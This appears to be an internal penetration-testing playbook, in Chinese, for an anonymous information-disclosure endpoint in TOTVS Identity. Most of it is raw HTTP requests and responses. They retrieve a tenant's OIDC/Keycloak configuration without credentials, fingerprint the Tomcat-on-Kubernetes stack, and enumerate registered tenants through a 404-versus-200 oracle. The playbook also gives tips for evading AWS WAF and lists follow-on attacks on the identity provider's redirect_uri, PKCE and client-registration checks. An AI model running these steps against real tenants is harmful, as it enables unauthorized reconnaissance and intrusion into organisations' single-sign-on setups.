# TOTVS Identity /api/social-login/v1/providers 匿名取回租户 OIDC 配置

> 本条已合并 2026-11-14 task#35 的两次实测（finding 1709 + finding 1713），新增 companyDomain 归并规律与三态租户存在性 oracle。

## 1. 定栈（无参数 → 回显内部异常类）

```
GET /api/social-login/v1/providers HTTP/2
Host: <IDM_HOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36
Accept-Language: pt-BR,pt;q=0.9,en;q=0.8
Accept: application/json, text/plain, */*
```

```
HTTP/2 400
content-type: application/json
via: 1.1 <hash>.cloudfront.net (CloudFront)
x-amz-cf-id: <base64>
x-idm-task-id: <32hex>

{"code":"IDM_SYNC_ERROR_0001",
 "message":"An error occurred during data synchronization",
 "detailedMessage":"An error occurred during data synchronization",
 "causedBy":"com.fluig.identity.core.exception.BaseException"}
```

## 2. 取租户 OIDC 配置（核心）

```
GET /api/social-login/v1/providers?companyDomain=<TENANT> HTTP/2
Host: <IDM_HOST>
User-Agent: <同上完整 Chrome UA>
Accept: application/json, text/plain, */*
```

```
HTTP/2 200
content-type: application/json
content-length: 1229

{
  "hasNext": false,
  "totalSize": 1,
  "items": [{
    "name": "RHSSO",
    "providerId": "<uuid>",
    "clientId": "<public-client-id>",
    "authURI":   "https://<IDP_HOST>/auth/realms/<REALM>/protocol/openid-connect/auth",
    "tokenURI":  "https://<IDP_HOST>/auth/realms/<REALM>/protocol/openid-connect/token",
    "authProviderCertURI": "https://<IDP_HOST>/auth/realms/<REALM>/protocol/openid-connect/certs",
    "meURI":     "https://<IDP_HOST>/auth/realms/<REALM>/protocol/openid-connect/userinfo",
    "scopes": ["openid", "<client-scope>", "email", "profile"],
    "issuer": "https://<IDP_HOST>/auth/realms/<REALM>",
    "providerType": "GENERIC",
    "protocolType": "OIDC",
    "grantType": "AUTHORIZE",
    "pkce": false,
    "nonce": false,
    "authenticationParamType": "FORM_PARAM_AND_BASIC"
  }]
}
```

> 无 secret、无 token 泄露；泄露面是「SSO 集成拓扑 + 一枚真实在用的 public client 标识 + IdP 主机与 realm 名」。本例生产站点把 IdP 配到 idp-<env>.<domain>（homolog 认证域）→ 生产-测试环境串接的配置缺陷。

## 3. 兄弟路由泄露实现栈

```
GET /cloudpass/directory/list HTTP/2
Host: <IDM_HOST>
User-Agent: <同上完整 Chrome UA>
```

```
HTTP/2 302
Location: https://<IDM_HOST>/cloudpass/?forward=%2Fdirectory%2Flist
x-idm-pod-name: tomcat-<rs>-<pod>
x-idm-task-id: <32hex>
Set-Cookie: INGRESSCOOKIE=<...>; JSESSIONID=<...>
```

→ Tomcat on K8s ingress（ingress cookie 亲和 + pod 名），可作为后续路径爆破/日志追踪的指纹。

## 4. 阴性对照

```
GET /zzz-sec-test-<rand> HTTP/2
Host: <IDM_HOST>
```

期望 `HTTP/2 404`、0 字节、无 `x-idm-*` 头。若对照也返回 JSON/400，说明命中的是边缘统一错误页，前几步结论不成立。

## 5. 判据汇总

| 步骤 | 硬指标 |
|---|---|
| 1 | 400 + `causedBy: com.fluig.identity.core.exception.BaseException` + `x-idm-task-id` |
| 2 | 200 + `items[0].clientId/authURI/issuer` 齐全，`totalSize>=1` |
| 3 | 302 + `x-idm-pod-name` + `x-idm-task-id` |
| 4 | 404 / 0B / 无 `x-idm-*` |

## 6. 失败模式

- **403 + 919B**：UA 被 AWS WAF 命中（测试后缀最容易被拦）→ 换纯浏览器 UA。
- **items 为空**：`companyDomain` 与该租户不匹配；换个候选，不等于端点关闭。
- **假 200/假 400**：本机代理/MITM 改写了请求 → `--noproxy '*'` 或 `requests(trust_env=False)`。

## 7. 复用去向

拿到的 `clientId` + `REALM` + IdP 端点，直接对本目标 Keycloak/RH-SSO 做定向测试：
`/auth/realms/<REALM>/.well-known/openid-configuration`、`/protocol/openid-connect/{auth,token,certs}`、公开客户端 redirect_uri 白名单与 PKCE 校验、DCR 匿名注册。
注意：`Cliente não encontrado` 只能说明该 client 未在该 realm 注册，不能反推 IdP 端点不存在。

## 8. companyDomain 的归并规律与三态租户存在性 oracle（2026-11-14 补充实测）

**键是域名的第一段标签（first label），不是完整 hostname。** 实测：

```
GET /api/social-login/v1/providers?companyDomain=<brand>.<vendor-host>   → 200 / 1229B / sha256 1ea298f0…
GET /api/social-login/v1/providers?companyDomain=<brand>.<corp-domain>   → 200 / 1229B / 同 sha256
```

两条不同后缀的查询被归并到同一租户、响应逐字节相同；同一条重发亦逐字节一致（非缓存/非偶发，实测两次同 sha）。

三态分层（同一路径、零凭据）：

| companyDomain | 响应 | 含义 |
|---|---|---|
| 已存在租户 + 已配置 IdP | `200` + `items[]` 含配置（本例 1229B） | 命中，可取全量 IdP 配置 |
| 已存在租户 + 未配置 IdP（如厂商自有租户 `totvs.app`） | `200` + `{"hasNext":false,"totalSize":0,"items":[]}`（约 42B） | 租户存在、无提供方 |
| 不存在的租户 | `404` + `{"code":"IDM_BASE_0002","message":"The requested resource do not exist."}`（约 130B） | 租户不存在 |

因此 `companyDomain` 同时是一个匿名的公司/租户存在性 oracle：`404` vs `200` 即可二分，可枚举该身份枢纽上已注册的公司子域，且不触发任何写操作。

阴性注意：不要把它与边缘 404 混淆 —— 业务 404 带 JSON `code` 且响应层有 `x-idm-task-id`；边缘 404 是 0B、无 `x-idm-*` 头。